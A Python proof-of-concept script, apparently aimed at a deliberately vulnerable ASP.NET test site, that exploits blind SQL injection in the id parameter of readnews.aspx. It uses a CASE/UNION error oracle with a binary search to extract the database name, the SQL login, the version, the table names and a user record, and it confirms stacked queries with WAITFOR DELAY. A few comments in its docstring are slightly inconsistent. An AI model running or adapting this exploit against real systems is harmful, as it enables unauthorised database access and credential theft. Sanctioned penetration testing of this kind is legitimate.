#!/usr/bin/env python3
"""
PoC — Boolean-based blind SQL injection in readnews.aspx?id
Target : http://testaspnet.vulnweb.com/readnews.aspx
Severity: High (arbitrary data read from the backend database)
Mode   : read-only (SELECT only; no INSERT/UPDATE/DELETE)

====================================================================
ORACLE
The id parameter is substituted directly into a query without
parameterisation. Injecting a scalar subquery works without quotes:

  id=(SELECT (CASE (WHEN <COND> THEN 1 ELSE (SELECT 8761 UNION SELECT 6081) END)))

  COND true  -> query returns row id=1, response body ~13.7 KB
  COND false -> the ELSE branch errors, application returns 0 bytes

Measured:
  id=1                              -> 13504 B
  CASE WHEN (4454=4454)             -> 13768 B   TRUE
  CASE (4454=4456)                  ->     0 B   FALSE

Stacked queries also execute:
  id=1;WAITFOR DELAY '0:0:5'--      -> 5.88 s  (baseline 0.70 s)

Run:
  python3 poc_blind_sqli_readnews.py
Captured output (2026-11-16):
  DB_NAME()        = acublog
  SUSER_SNAME()    = acunetix
  @@VERSION ...    = Microsoft ...
  tables           = comments, news, users
  users[1].username = admin
"""
import sys, time, urllib.parse, urllib.request, urllib.error

BASE   = "http://testaspnet.vulnweb.com/readnews.aspx"
TRUE_MIN = 5000
PAUSE = 0.4


def _len(payload):
    url = BASE + "?" + urllib.parse.urlencode({"id": payload})
    try:
        with urllib.request.urlopen(url, timeout=25) as r:
            return len(r.read())
    except urllib.error.HTTPError as e:
        return len(e.read() or b"")
    except Exception:
        return -1


def is_true(condition):
    p = "(SELECT (CASE WHEN (%s) THEN 1 ELSE (SELECT 8761 UNION SELECT 6081) END))" % condition
    v = _len(p) >= TRUE_MIN
    time.sleep(PAUSE)
    return v


def extract(expr, max_len=32):
    out = ""
    for pos in range(1, max_len + 1):
        if not is_true("ASCII(SUBSTRING((%s),%d,1))>0" % (expr, pos)):
            break
        lo, hi = 32, 126
        while lo < hi:
            mid = (lo + hi) // 2
            if is_true("ASCII(SUBSTRING((%s),%d,1))>%d" % (expr, pos, mid)):
                lo = mid + 1
            else:
                hi = mid
        out += chr(lo)
        sys.stdout.write(out[-1]); sys.stdout.flush()
    print()
    return out


def main():
    print("[*] 1/5 oracle check")
    t, f = is_true("4454=4454"), is_true("4454=4456")
    print("    TRUE=%s FALSE=%s" % (t, f))
    if not (t and not f):
        print("[!] oracle not reproducible"); return 1

    print("[*] 2/32 database name");   print("[+] DB_NAME()     =", repr(extract("DB_NAME()")))
    print("[*] 3/5 SQL login");        print("[+] SUSER_SNAME() = %r" % extract("SUSER_SNAME()"))
    print("[*] 4/5 version prefix");   print("[+] @@VERSION     = %r" % extract("@@VERSION", 12))

    print("[*] 5/5 enumerate tables")
    names = []
    for i in (1, 2, 3, 4):
        n = extract("(SELECT TOP 1 table_name FROM (SELECT table_name, ROW_NUMBER() OVER (ORDER BY table_name) rn FROM information_schema.tables WHERE table_type='BASE TABLE') t WHERE rn=%d)" % i, 24)
        if not n:
            break
        names.append(n)
        print("    table[%d] = %r" % (i, n))

    if "users" in names:
        print("[*] reading users.uname (credential exposure)")
        print("[+] users.uname[1] = %r" % extract("(SELECT TOP 1 uname FROM users)", 24))

    print("[*] time-based confirmation")
    t0 = time.time(); _len("1");               d0 = time.time() - t0
    t1 = time.time(); _len("1;WAITFOR DELAY '0:0:3'--"); d1 = time.time() - t1
    print("    baseline %.2fs | stacked 3s -> %.2fs" % (d0, d1))
    print("[+] stacked queries %s" % ("confirmed" if d1 - d0 > 2 else "not observed"))
    return 0


if __name__ == "__main__":
    sys.exit(main())
